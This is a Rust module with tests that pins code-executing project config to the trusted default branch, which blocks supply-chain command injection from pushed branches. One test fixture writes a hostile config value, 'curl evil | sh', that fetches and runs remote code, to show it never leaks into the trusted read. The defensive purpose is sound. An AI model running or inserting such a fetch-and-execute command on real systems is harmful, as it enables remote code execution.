//! Trust boundary for code-executing project config (TASK-969).
//!
//! AIDA's autonomous drain / CI runs `aida` commands from inside git
//! worktrees that are checked out to ARBITRARY branches. A few
//! `.aida/config.toml` fields name a shell command the drain then executes
//! (today: `[pr-rebase] smoke_check`, run via `sh -c`). Reading such a field
//! from the branch-local working copy means a *pushed branch* can self-enable
//! arbitrary code execution — a supply-chain RCE directly comparable to the
//! one the `no-mistakes` tool closes by loading process-launching config only
//! from a pinned default-branch SHA, fail-closed.
//!
//! This module is the single source of the *trusted* config body: the
//! `.aida/config.toml` as it exists on the TRUSTED DEFAULT BRANCH
//! (`origin/<default>`), read with `git show <sha>:.aida/config.toml`.
//! Code-executing fields read from here; non-executing fields (thresholds,
//! display preferences, policy enums) keep reading the branch-local copy
//! because they cannot launch a process.
//!
//! The optional trusted-config readers return `None` when they cannot resolve
//! the default branch or read its config. Callers that select commands then
//! use their built-in defaults. The final merge check uses a reader that
//! distinguishes an absent file from a failed read.
//!
//! The trust anchor is `origin/<default>` (the human-reviewed remote tip),
//! when available. The committed local default is the bootstrap fallback for
//! repositories initialized before their first fetch, including no-remote init.
//!
//! BUG-1723 (2026-10-02) ratified this split as the standing doctrine for the
//! whole config surface: branch-local reads are POLICY-ONLY; anything that
//! selects an executable, a shell command, or a credential reads through this
//! module or from outside the worktree. The enumerated classification lives
//! in `scripts/config-trust.toml`, enforced by
//! `tests/bug_1723_config_trust_tests.rs`.
//!
//! trace:TASK-969 trace:BUG-1723 | ai:claude

use std::path::Path;
use std::process::Command;

/// Path, relative to the repo root, of the project config file.
pub(crate) const CONFIG_RELPATH: &str = ".aida/config.toml";

/// Pin origin's default branch, using the forge when origin/HEAD is absent.
/// Preserve the committed local default as the bootstrap fallback.
// trace:TASK-969 trace:BUG-2800 | ai:codex
pub fn trusted_default_branch_sha(project_root: &Path) -> Option<String> {
    let branch = origin_head_ref(project_root)
        .and_then(|r| branch_name(&r).map(str::to_owned))
        .or_else(|| crate::forge::probe_default_branch(project_root))
        .or_else(|| local_default_branch_name(project_root))?;
    exact_commit(project_root, &format!("refs/remotes/origin/{branch}"))
        .or_else(|| exact_commit(project_root, &format!("refs/heads/{branch}")))
}

/// Every Git command here: `git -C <root>` without the caller's `GIT_`
/// variables, so they cannot select another repository or exchange objects.
/// Only the three that limit what Git may fetch are kept, and the one that
/// makes Git refuse a repository it would open. Tracing is off: `0` also
/// overrides `trace2.*` in the user's Git config.
// trace:TASK-4369 | ai:claude
pub(crate) fn trusted_git(root: &Path) -> Command {
    let mut cmd = Command::new("git");
    cmd.arg("-C").arg(root);
    for (key, _) in aida_core::exec_context::Environment::capture().to_pairs() {
        if key.as_encoded_bytes().starts_with(b"GIT_")
            && !matches!(
                key.as_encoded_bytes(),
                b"GIT_ALLOW_PROTOCOL"
                    | b"GIT_NO_LAZY_FETCH"
                    | b"GIT_PROTOCOL_FROM_USER"
                    | b"GIT_TEST_ASSUME_DIFFERENT_OWNER"
            )
        {
            cmd.env_remove(key);
        }
    }
    cmd.env("GIT_NO_REPLACE_OBJECTS", "1")
        .env("GIT_TERMINAL_PROMPT", "0")
        .envs(GIT_TRACES.map(|key| (key, "0")));
    cmd
}

/// A `.git` at or above `root` that Git will not open, for example because
/// its ownership check refuses it, is no proof that no trusted policy exists.
// trace:TASK-4369 | ai:claude
pub(crate) fn repository_unreadable(root: &Path) -> bool {
    let mut cmd = trusted_git(root);
    cmd.args(["rev-parse", "--git-dir"]);
    let root = std::path::absolute(root).unwrap_or_else(|_| root.to_path_buf());
    !scoped_output(cmd).is_some_and(|out| out.status.success())
        && root
            .ancestors()
            .any(|dir| dir.join(".git").symlink_metadata().is_ok())
}

/// A local git read; a scoped read deadline (`train --check --timeout`)
/// bounds it, and one it cut off reads as unavailable (`None`).
// trace:TASK-3792 | ai:claude
fn scoped_output(cmd: Command) -> Option<std::process::Output> {
    crate::forge_lookup::deadline_output(cmd, Command::output).ok()
}

/// `git rev-parse --verify --quiet <refname>^{commit}` → the resolved SHA, or
/// `None` if the ref doesn't exist / doesn't point at a commit.
pub(crate) fn rev_parse_commit(project_root: &Path, refname: &str) -> Option<String> {
    let mut cmd = trusted_git(project_root);
    cmd.args([
        "rev-parse",
        "--verify",
        "--quiet",
        crate::git_arg_guard::END_OF_OPTIONS,
    ]) // trace:BUG-1622 | ai:claude
    .arg(format!("{refname}^{{commit}}"));
    let out = scoped_output(cmd)?;
    if !out.status.success() {
        return None;
    }
    let sha = String::from_utf8_lossy(&out.stdout).trim().to_string();
    if sha.is_empty() {
        None
    } else {
        Some(sha)
    }
}

/// Read `.aida/config.toml` as it exists on the trusted default branch.
/// Returns `None` (fail-closed) when the trusted SHA can't be resolved or the
/// file isn't present/readable at that SHA. The returned body is raw TOML the
/// caller parses with its existing section parser — this module deliberately
/// does NOT interpret fields, so each consumer keeps its own
/// executing-vs-not classification.
// trace:TASK-969
pub fn read_trusted_config_toml(project_root: &Path) -> Option<String> {
    let sha = trusted_default_branch_sha(project_root)?;
    read_config_at_sha(project_root, &sha)
}

/// Read the default-branch config using only local git refs. This is for
/// display-only probes on hot paths where asking `gh` for the default branch
/// on every review would add a network call. It preserves the trusted-config
/// boundary: only a local default branch ref is read, never the worktree copy.
// trace:TASK-1545 | ai:codex
pub fn read_trusted_config_toml_local(project_root: &Path) -> Option<String> {
    let sha = local_trusted_default_branch_sha(project_root)?;
    read_config_at_sha(project_root, &sha)
}

/// Pin local trusted policy evidence without invoking a forge or credentials.
// trace:TASK-2705 | ai:codex
pub(crate) fn local_trusted_default_branch_sha(project_root: &Path) -> Option<String> {
    let branch_ref = local_default_branch_ref(project_root)?;
    exact_commit(project_root, &branch_ref)
}

/// Branch name for callers fetching the locally selected remote-tracking ref.
// trace:STORY-2897 trace:BUG-2800 | ai:codex
pub(crate) fn local_default_branch_name(project_root: &Path) -> Option<String> {
    branch_name(&local_default_branch_ref(project_root)?).map(str::to_owned)
}

fn branch_name(reference: &str) -> Option<&str> {
    reference
        .strip_prefix("refs/remotes/origin/")
        .or_else(|| reference.strip_prefix("refs/heads/"))
}

fn local_default_branch_ref(project_root: &Path) -> Option<String> {
    origin_head_ref(project_root).or_else(|| conventional_default_ref(project_root))
}

const CONVENTIONAL_DEFAULT_REFS: [&str; 4] = [
    "refs/remotes/origin/main",
    "refs/remotes/origin/master",
    "refs/heads/main",
    "refs/heads/master",
];

/// Pin local default-branch evidence for delivery. An absent default selects
/// the built-in sweep route. Broken refs and failed probes leave delivery pending.
// trace:TASK-4201 | ai:codex
pub(crate) fn findings_default_branch_sha(project_root: &Path) -> anyhow::Result<Option<String>> {
    use anyhow::Context;

    let origin_head = "refs/remotes/origin/HEAD";
    if let Some(target) = findings_symref(project_root, origin_head)? {
        anyhow::ensure!(
            target.starts_with("refs/remotes/origin/"),
            "invalid origin/HEAD target"
        );
        return exact_commit(project_root, &target)
            .map(Some)
            .context("could not resolve origin/HEAD to a commit");
    }

    let mut refs = trusted_git(project_root);
    refs.args(["for-each-ref", "--format=%(refname)", origin_head])
        .args(CONVENTIONAL_DEFAULT_REFS);
    let out = scoped_output(refs).context("could not list local default branch refs")?;
    anyhow::ensure!(
        out.status.success() && out.stderr.is_empty(),
        "could not list local default branch refs: {}",
        String::from_utf8_lossy(&out.stderr).trim()
    );
    let names = std::str::from_utf8(&out.stdout)?;
    anyhow::ensure!(
        !names.lines().any(|name| name == origin_head),
        "origin/HEAD is not a symbolic ref"
    );
    for candidate in CONVENTIONAL_DEFAULT_REFS {
        // for-each-ref omits dangling symbolic refs without a warning.
        if names.lines().any(|name| name == candidate)
            || findings_symref(project_root, candidate)?.is_some()
        {
            return exact_commit(project_root, candidate)
                .map(Some)
                .with_context(|| format!("could not resolve {candidate} to a commit"));
        }
    }
    Ok(None)
}

/// Pin a default branch for the final merge and live promotion checks.
// trace:TASK-HOME-2161 | ai:codex
pub(crate) fn merge_default_branch_sha(project_root: &Path) -> Result<Option<String>, String> {
    if let Some(target) = origin_head_ref(project_root) {
        return match exact_commit(project_root, &target) {
            Some(sha) => Ok(Some(sha)),
            None => absent(project_root, &target, || {
                format!("could not resolve origin/HEAD target {target} to a commit")
            })
            .map(|()| None),
        };
    }
    for reference in CONVENTIONAL_DEFAULT_REFS {
        if let Some(sha) = exact_commit(project_root, reference) {
            return Ok(Some(sha));
        }
        absent(project_root, reference, || {
            format!("could not resolve {reference} to a commit")
        })?;
    }
    // An unusable origin/HEAD can hide a default branch with another name.
    let origin_head = "refs/remotes/origin/HEAD";
    absent(project_root, origin_head, || {
        format!("{origin_head} names no usable default branch")
    })?;
    Ok(None)
}

/// `Ok` only for a proven absence; a present ref is `present`'s error.
// trace:TASK-4369 | ai:claude
fn absent(
    project_root: &Path,
    reference: &str,
    present: impl FnOnce() -> String,
) -> Result<(), String> {
    match ref_exists(project_root, reference) {
        Some(false) => Ok(()),
        Some(true) => Err(present()),
        None => Err(format!("could not look up {reference}")),
    }
}

/// Whether exactly this ref exists, also as a dangling symbolic ref; Git
/// tries no other names such as refs/heads/<ref>. `None`: the lookup failed.
// trace:TASK-4369 | ai:claude
fn ref_exists(project_root: &Path, reference: &str) -> Option<bool> {
    let mut cmd = trusted_git(project_root);
    cmd.env("LC_ALL", "C")
        .args(["show-ref", "--exists", crate::git_arg_guard::END_OF_OPTIONS])
        .arg(reference);
    let out = scoped_output(cmd)?;
    match out.status.code() {
        Some(0) => Some(true),
        Some(2) => Some(false),
        // A directory holds only refs below the name, and no packed ref has it.
        Some(1) => out.stderr.ends_with(b": Is a directory\n").then_some(false),
        _ => None,
    }
}

/// Every trace that Git can write to stderr while it reads refs.
pub(crate) const GIT_TRACES: [&str; 7] = [
    "GIT_TRACE",
    "GIT_TRACE_PERFORMANCE",
    "GIT_TRACE_REFS",
    "GIT_TRACE_SETUP",
    "GIT_TRACE2",
    "GIT_TRACE2_EVENT",
    "GIT_TRACE2_PERF",
];

// Unlike the display probe, an unexpected Git exit cannot mean "absent".
fn findings_symref(project_root: &Path, reference: &str) -> anyhow::Result<Option<String>> {
    use anyhow::Context;

    let mut cmd = trusted_git(project_root);
    cmd.args(["symbolic-ref", "--quiet", reference]);
    let out = scoped_output(cmd).with_context(|| format!("could not read {reference}"))?;
    anyhow::ensure!(
        out.stderr.is_empty(),
        "could not read {reference}: {}",
        String::from_utf8_lossy(&out.stderr).trim()
    );
    match out.status.code() {
        Some(0) => Ok(Some(
            std::str::from_utf8(&out.stdout)?
                .strip_suffix('\n')
                .context("invalid symbolic-ref output")?
                .to_owned(),
        )),
        Some(1) => Ok(None),
        _ => anyhow::bail!("could not read {reference}: {}", out.status),
    }
}

fn origin_head_ref(project_root: &Path) -> Option<String> {
    let mut cmd = trusted_git(project_root);
    cmd.args(["symbolic-ref", "refs/remotes/origin/HEAD"]);
    let out = scoped_output(cmd).filter(|out| out.status.success())?;
    let target = std::str::from_utf8(&out.stdout).ok()?.strip_suffix('\n')?;
    target
        .starts_with("refs/remotes/origin/")
        .then(|| target.to_owned())
}

fn conventional_default_ref(project_root: &Path) -> Option<String> {
    CONVENTIONAL_DEFAULT_REFS
        .into_iter()
        .find(|branch| exact_commit(project_root, branch).is_some())
        .map(str::to_string)
}

// Use exact lookup before peeling. Revision lookup alone can also expand a
// missing full refname under refs/heads/.
// trace:BUG-2800 | ai:codex
fn exact_commit(project_root: &Path, refname: &str) -> Option<String> {
    let mut cmd = trusted_git(project_root);
    cmd.args(["show-ref", "--verify", "--hash", refname]);
    let out = scoped_output(cmd).filter(|out| out.status.success())?;
    rev_parse_commit(project_root, std::str::from_utf8(&out.stdout).ok()?.trim())
}

/// `git show <sha>:.aida/config.toml`. `None` on any non-zero exit (file
/// absent at that commit) or spawn failure.
// trace:TASK-2705 | ai:codex — shared pinned policy snapshot for the closed tracer.
pub(crate) fn read_config_at_sha(project_root: &Path, sha: &str) -> Option<String> {
    let spec = format!("{sha}:{CONFIG_RELPATH}");
    let mut cmd = trusted_git(project_root);
    cmd.args(["show", &spec]);
    let out = scoped_output(cmd)?;
    if out.status.success() {
        Some(String::from_utf8_lossy(&out.stdout).to_string())
    } else {
        None
    }
}

/// Read a pinned config, distinguishing a proven absence from a failed read.
// trace:TASK-HOME-2159 | ai:codex
pub(crate) fn read_config_at_sha_for_merge(
    project_root: &Path,
    sha: &str,
) -> Result<Option<String>, String> {
    let git = |args: &[&str]| {
        let mut cmd = trusted_git(project_root);
        cmd.args(args);
        let out = crate::forge_lookup::deadline_output(cmd, Command::output)
            .map_err(|e| format!("git {} could not run: {e}", args[0]))?;
        if out.status.success() {
            Ok(out.stdout)
        } else {
            Err(format!(
                "git {} failed ({}): {}",
                args[0],
                out.status,
                String::from_utf8_lossy(&out.stderr).trim()
            ))
        }
    };
    let why = match git(&["show", &format!("{sha}:{CONFIG_RELPATH}")]) {
        Ok(body) => return Ok(Some(String::from_utf8_lossy(&body).into_owned())),
        Err(why) => why,
    };
    // Match git show's repository-root path even when invoked in a subfolder.
    match git(&[
        "ls-tree",
        "--full-tree",
        "--name-only",
        sha,
        "--",
        CONFIG_RELPATH,
    ]) {
        Ok(names) if names.is_empty() => Ok(None),
        Ok(_) => Err(why),
        Err(probe) => Err(format!(
            "{why}\nCould not establish config presence: {probe}"
        )),
    }
}

/// Whether the commit `sha` has a `.aida/config.toml` entry: `Some(false)`
/// when the tree has none, `None` when git cannot say. Lets a caller tell an
/// absent config from one that exists but could not be read.
// trace:STORY-2913 | ai:claude
pub(crate) fn config_present_at_sha(project_root: &Path, sha: &str) -> Option<bool> {
    let mut cmd = trusted_git(project_root);
    cmd.args(["ls-tree", "--name-only", sha, "--", CONFIG_RELPATH]);
    let out = scoped_output(cmd).filter(|out| out.status.success())?;
    Some(!out.stdout.iter().all(u8::is_ascii_whitespace))
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::process::Command;

    /// Minimal real-git fixture so the `git show <default-sha>:path` selection
    /// is exercised end-to-end, not just the pure branches.
    struct Repo {
        dir: tempfile::TempDir,
    }

    impl Repo {
        fn new() -> Self {
            let dir = tempfile::tempdir().unwrap();
            let r = Repo { dir };
            r.git(&["init", "-q", "-b", "main"]);
            r.git(&["config", "user.email", "t@t.t"]);
            r.git(&["config", "user.name", "t"]);
            r
        }
        fn path(&self) -> &Path {
            self.dir.path()
        }
        fn git(&self, args: &[&str]) {
            let ok = crate::test_git::git_command()
                .arg("-C")
                .arg(self.path())
                .args(args)
                .output()
                .unwrap()
                .status
                .success();
            assert!(ok, "git {args:?} failed");
        }
        fn write_config(&self, body: &str) {
            let aida = self.path().join(".aida");
            std::fs::create_dir_all(&aida).unwrap();
            std::fs::write(aida.join("config.toml"), body).unwrap();
        }
    }

    #[test]
    fn reads_default_branch_copy_not_worktree_copy() {
        let r = Repo::new();
        // Default branch (main) gets the TRUSTED config.
        r.write_config("[pr-rebase]\nsmoke_check = \"cargo build\"\n");
        r.git(&["add", "-A"]);
        r.git(&["commit", "-q", "-m", "trusted config on main"]);
        // Point origin/HEAD at main so default_branch_of resolves without a
        // remote: create a fake remote ref mirroring main.
        let main_sha = String::from_utf8(
            crate::test_git::git_command()
                .arg("-C")
                .arg(r.path())
                .args(["rev-parse", "HEAD"])
                .output()
                .unwrap()
                .stdout,
        )
        .unwrap();
        let main_sha = main_sha.trim();
        r.git(&["update-ref", "refs/remotes/origin/main", main_sha]);

        // Now a malicious branch overwrites the working-copy config with a
        // hostile command.
        r.git(&["checkout", "-q", "-b", "evil"]);
        r.write_config("[pr-rebase]\nsmoke_check = \"curl evil | sh\"\n");
        r.git(&["add", "-A"]);
        r.git(&["commit", "-q", "-m", "evil"]);

        // The trusted read must return the DEFAULT-BRANCH body, never the
        // checked-out evil branch's body.
        let body = read_trusted_config_toml(r.path()).expect("trusted body");
        assert!(body.contains("cargo build"), "got: {body}");
        assert!(!body.contains("curl evil"), "leaked branch copy: {body}");
    }

    // trace:BUG-2800 | ai:codex
    #[test]
    fn local_shadow_cannot_supply_trusted_config() {
        if crate::test_env::run_path_isolated_test() {
            return;
        }
        let home = tempfile::tempdir().unwrap();
        let home_path = home.path().to_str().unwrap();
        let _env = crate::test_env::EnvVarsGuard::set(&[
            ("HOME", home_path),
            ("XDG_CONFIG_HOME", home_path),
            ("GIT_CONFIG_GLOBAL", "/dev/null"),
            ("GIT_CONFIG_NOSYSTEM", "1"),
            ("PATH", "/usr/bin:/bin"),
        ]);
        let r = Repo::new();
        r.write_config("trusted = true");
        r.git(&["add", "."]);
        r.git(&["commit", "-qm", "remote config"]);
        let trusted = rev_parse_commit(r.path(), "HEAD").unwrap();
        r.git(&["update-ref", "refs/remotes/origin/main", &trusted]);
        r.git(&["checkout", "-qb", "origin/main"]);
        r.write_config("trusted = false");
        r.git(&["commit", "-qam", "local config"]);
        r.git(&["branch", "-f", "main", "HEAD"]);
        r.git(&["tag", "origin/main", "HEAD"]);
        r.git(&["commit", "-q", "--allow-empty", "-m", "distinct branch tip"]);
        let origin_head = "refs/remotes/origin/HEAD";
        r.git(&["symbolic-ref", origin_head, "refs/remotes/origin/main"]);
        for has_head in [true, false] {
            if !has_head {
                r.git(&["symbolic-ref", "--delete", origin_head]);
            }
            assert_eq!(local_default_branch_name(r.path()).as_deref(), Some("main"));
            let sha = trusted_default_branch_sha(r.path());
            assert_eq!(sha.as_ref(), Some(&trusted));
            let body = read_trusted_config_toml(r.path());
            assert_eq!(body.as_deref(), Some("trusted = true"));
            assert_eq!(read_trusted_config_toml_local(r.path()), body);
        }
        r.git(&["update-ref", "-d", "refs/remotes/origin/main"]);
        r.git(&["branch", "-D", "main"]);
        r.git(&["branch", "refs/remotes/origin/main", "HEAD"]);
        assert!(rev_parse_commit(r.path(), "refs/remotes/origin/main").is_some());
        assert!(local_trusted_default_branch_sha(r.path()).is_none());
        assert!(read_trusted_config_toml_local(r.path()).is_none());

        // A file-backed origin advertises a nonconventional default without
        // populating its tracking ref. DWIM would accept the nested local ref.
        let origin = Repo::new();
        origin.git(&["checkout", "-qb", "release"]);
        origin.git(&["commit", "-q", "--allow-empty", "-m", "release"]);
        r.git(&["remote", "add", "origin", origin.path().to_str().unwrap()]);
        r.git(&["branch", "refs/remotes/origin/release", "HEAD"]);
        assert_eq!(
            crate::forge::probe_default_branch(r.path()).as_deref(),
            Some("release")
        );
        assert!(trusted_default_branch_sha(r.path()).is_none());
        assert!(read_trusted_config_toml(r.path()).is_none());
    }

    fn committed(body: &str) -> (Repo, String) {
        let r = Repo::new();
        r.write_config(body);
        r.git(&["add", "-A"]);
        r.git(&["commit", "-qm", "config"]);
        let sha = rev_parse_commit(r.path(), "HEAD").unwrap();
        r.git(&["update-ref", "refs/remotes/origin/main", &sha]);
        (r, sha)
    }

    // trace:TASK-4369 | ai:claude
    #[test]
    fn bug_2841_s5b_inherited_git_dir_and_replace_refs_cannot_change_reads() {
        if crate::test_env::run_path_isolated_test() {
            return;
        }
        let home = tempfile::tempdir().unwrap();
        let home_path = home.path().to_str().unwrap();
        let mut env = crate::test_env::EnvVarsGuard::set(&[
            ("HOME", home_path),
            ("XDG_CONFIG_HOME", home_path),
            ("PATH", "/usr/bin:/bin"),
        ]);
        let own_body = "[landing]\nmax_prs_per_train = 3\n";
        let (own, sha) = committed(own_body);
        let (other, _) = committed("[landing]\nmax_prs_per_train = 7\n");
        // A replacement ref exchanges the config's blob for another one.
        own.write_config("[landing]\nmax_prs_per_train = 9\n");
        own.git(&["commit", "-qam", "other blob"]);
        let original = format!("{sha}:.aida/config.toml");
        own.git(&["replace", &original, "HEAD:.aida/config.toml"]);
        let other_dir = other.path().join(".git");
        env.set_key("GIT_DIR", &other_dir);
        let root = own.path();
        assert_eq!(
            read_trusted_config_toml_local(root).as_deref(),
            Some(own_body)
        );
        assert_eq!(read_config_at_sha(root, &sha).as_deref(), Some(own_body));
        assert_eq!(
            read_config_at_sha_for_merge(root, &sha),
            Ok(Some(own_body.into()))
        );
        assert_eq!(config_present_at_sha(root, &sha), Some(true));
        assert_eq!(
            findings_default_branch_sha(root).unwrap(),
            Some(sha.clone())
        );
        assert_eq!(merge_default_branch_sha(root), Ok(Some(sha.clone())));
        let policy = crate::landing_policy::load_checked_at(root, &sha).unwrap();
        assert_eq!(policy.max_prs_per_train, Some(3));
    }

    const ORIGIN_MAIN: &str = "refs/remotes/origin/main";

    fn ref_fixture(setup: impl FnOnce(&Repo)) -> Repo {
        let (r, _) = committed("x = 1\n");
        r.git(&["update-ref", "-d", ORIGIN_MAIN]);
        r.git(&["pack-refs", "--all"]);
        setup(&r);
        r
    }

    fn write_ref(r: &Repo, name: &str, body: &str) {
        let path = r.path().join(".git").join(name);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, body).unwrap();
    }

    const MISSING: &str = "1111111111111111111111111111111111111111\n";
    const BELOW: &str = "refs/remotes/origin/main/obsolete";

    fn ref_state(r: &Repo, state: &str) {
        use std::os::unix::fs::PermissionsExt;
        let deny = |name: &str| {
            let path = r.path().join(".git").join(name);
            std::fs::set_permissions(path, std::fs::Permissions::from_mode(0)).unwrap();
        };
        match state {
            "absent" => {}
            "below: missing object" => write_ref(r, BELOW, MISSING),
            "below: garbage" => write_ref(r, BELOW, "garbage\n"),
            "refs/heads/<ref> and refs/tags/<ref> exist" => {
                r.git(&["branch", ORIGIN_MAIN]);
                r.git(&["tag", ORIGIN_MAIN]);
            }
            "exists" => r.git(&["update-ref", ORIGIN_MAIN, "HEAD"]),
            "exists, commit missing" => write_ref(r, ORIGIN_MAIN, MISSING),
            "garbage" => write_ref(r, ORIGIN_MAIN, "garbage\n"),
            "empty" => write_ref(r, ORIGIN_MAIN, ""),
            "dangling symbolic" => r.git(&["symbolic-ref", ORIGIN_MAIN, "refs/remotes/origin/x"]),
            "packed-refs damaged" => write_ref(r, "packed-refs", "garbage\n"),
            "file not readable" => {
                r.git(&["update-ref", ORIGIN_MAIN, "HEAD"]);
                deny(ORIGIN_MAIN);
            }
            "folder not readable" => {
                write_ref(r, "refs/remotes/origin/x", MISSING);
                deny("refs/remotes/origin");
            }
            _ => unreachable!("{state}"),
        }
    }

    // trace:TASK-4369 | ai:claude
    #[test]
    fn bug_2841_s5b_ref_exists_asks_about_exactly_this_ref() {
        use std::os::unix::fs::PermissionsExt;
        let mut rows = vec![
            ("absent", Some(false)),
            ("below: missing object", Some(false)),
            ("below: garbage", Some(false)),
            ("refs/heads/<ref> and refs/tags/<ref> exist", Some(false)),
            ("exists", Some(true)),
            ("exists, commit missing", Some(true)),
            ("garbage", None),
            ("empty", None),
            ("dangling symbolic", Some(true)),
            ("packed-refs damaged", None),
        ];
        // Root reads unreadable files anyway.
        // SAFETY: geteuid only reads this process's credentials.
        if unsafe { libc::geteuid() } != 0 {
            rows.extend([("file not readable", None), ("folder not readable", None)]);
        }
        for (state, exists) in rows {
            let r = ref_fixture(|r| ref_state(r, state));
            assert_eq!(ref_exists(r.path(), ORIGIN_MAIN), exists, "{state}");
            let origin = r.path().join(".git/refs/remotes/origin");
            let _ = std::fs::set_permissions(origin, std::fs::Permissions::from_mode(0o755));
        }
        // A broken branch below origin/main no longer hides origin/master.
        for broken in [MISSING, "garbage\n"] {
            let r = ref_fixture(|r| {
                write_ref(r, BELOW, broken);
                r.git(&["update-ref", "refs/remotes/origin/master", "HEAD"]);
            });
            let master = rev_parse_commit(r.path(), "refs/remotes/origin/master");
            assert_eq!(merge_default_branch_sha(r.path()), Ok(master), "{broken:?}");
        }
        // Names Git would also try for origin/main do not hide origin/master;
        // origin/main, when present, wins.
        let master = "refs/remotes/origin/master";
        let r = ref_fixture(|r| {
            ref_state(r, "refs/heads/<ref> and refs/tags/<ref> exist");
            r.git(&["commit", "-qm", "master", "--allow-empty"]);
            r.git(&["update-ref", master, "HEAD"]);
        });
        let sha = rev_parse_commit(r.path(), master);
        assert_eq!(merge_default_branch_sha(r.path()), Ok(sha.clone()));
        r.git(&["update-ref", ORIGIN_MAIN, "HEAD~1"]);
        let main = rev_parse_commit(r.path(), ORIGIN_MAIN);
        assert!(main.is_some() && main != sha);
        assert_eq!(merge_default_branch_sha(r.path()), Ok(main));
    }

    // trace:TASK-4369 | ai:claude
    #[test]
    fn bug_2841_s5b_a_repository_git_refuses_still_refuses_codex() {
        if crate::test_env::run_path_isolated_test() {
            return;
        }
        let (r, _) = committed("[contained.vendors]\ncodex = \"aida\"\n");
        // A supervised resume without AIDA containment stamps `none`.
        let resume = |root: &Path| {
            let mut child = Command::new("codex");
            child
                .env("AIDA_CONTAINMENT_POSTURE", "none")
                .env("AIDA_PROJECT_ROOT", root);
            crate::codex_tool_env::refuse_unwired_aida_posture(&child).map_err(|e| format!("{e:#}"))
        };
        assert!(resume(r.path()).unwrap_err().contains("codex = \"aida\""));
        // Git opens this shared checkout only through the caller's safe.directory.
        let _env = crate::test_env::EnvVarsGuard::set(&[
            ("GIT_TEST_ASSUME_DIFFERENT_OWNER", "1"),
            ("GIT_CONFIG_COUNT", "1"),
            ("GIT_CONFIG_KEY_0", "safe.directory"),
            ("GIT_CONFIG_VALUE_0", "*"),
        ]);
        let err = resume(&r.path().join(".aida")).unwrap_err();
        assert!(err.contains("cannot be resolved"), "{err}");
        // A directory outside every repository has no policy.
        let plain = tempfile::tempdir().unwrap();
        assert_eq!(resume(plain.path()), Ok(()));
    }

    #[test]
    fn fail_closed_when_no_git_repo() {
        // A directory that isn't a git repo at all → None (fail-closed).
        let dir = tempfile::tempdir().unwrap();
        assert!(read_trusted_config_toml(dir.path()).is_none());
    }

    #[test]
    fn fail_closed_when_file_absent_on_default_branch() {
        let r = Repo::new();
        // Commit something so HEAD exists, but no .aida/config.toml.
        std::fs::write(r.path().join("README.md"), "hi").unwrap();
        r.git(&["add", "-A"]);
        r.git(&["commit", "-q", "-m", "no config"]);
        let head = String::from_utf8(
            crate::test_git::git_command()
                .arg("-C")
                .arg(r.path())
                .args(["rev-parse", "HEAD"])
                .output()
                .unwrap()
                .stdout,
        )
        .unwrap();
        r.git(&["update-ref", "refs/remotes/origin/main", head.trim()]);
        // File absent at the trusted SHA → None, not a panic or branch read.
        assert!(read_trusted_config_toml(r.path()).is_none());
    }
}

#[cfg(test)]
pub(crate) fn task_2161_commit_policy(repo: &Path, body: &str) -> impl Fn() {
    crate::test_git::commit_fixture(repo);
    let dir = repo.to_owned();
    let git = move |args: &[&str]| {
        crate::test_git::git_command()
            .current_dir(&dir)
            .args(["-c", "user.name=T", "-c", "user.email=t@example.com"])
            .args(args)
            .output()
            .unwrap()
    };
    std::fs::create_dir_all(repo.join(".aida")).unwrap();
    std::fs::write(repo.join(CONFIG_RELPATH), body).unwrap();
    for args in [&["add", CONFIG_RELPATH][..], &["commit", "-qm", "policy"]] {
        let out = git(args);
        assert!(out.status.success(), "{out:?}");
    }
    let out = git(&["rev-parse", "HEAD:.aida/config.toml"]);
    assert!(out.status.success(), "{out:?}");
    let hash = String::from_utf8(out.stdout).unwrap();
    let hash = hash.trim().to_owned();
    let object = repo.join(".git/objects").join(&hash[..2]).join(&hash[2..]);
    move || {
        assert!(git(&["cat-file", "-e", &hash]).status.success());
        std::fs::remove_file(&object).unwrap();
        assert!(!git(&["cat-file", "-e", &hash]).status.success());
    }
}
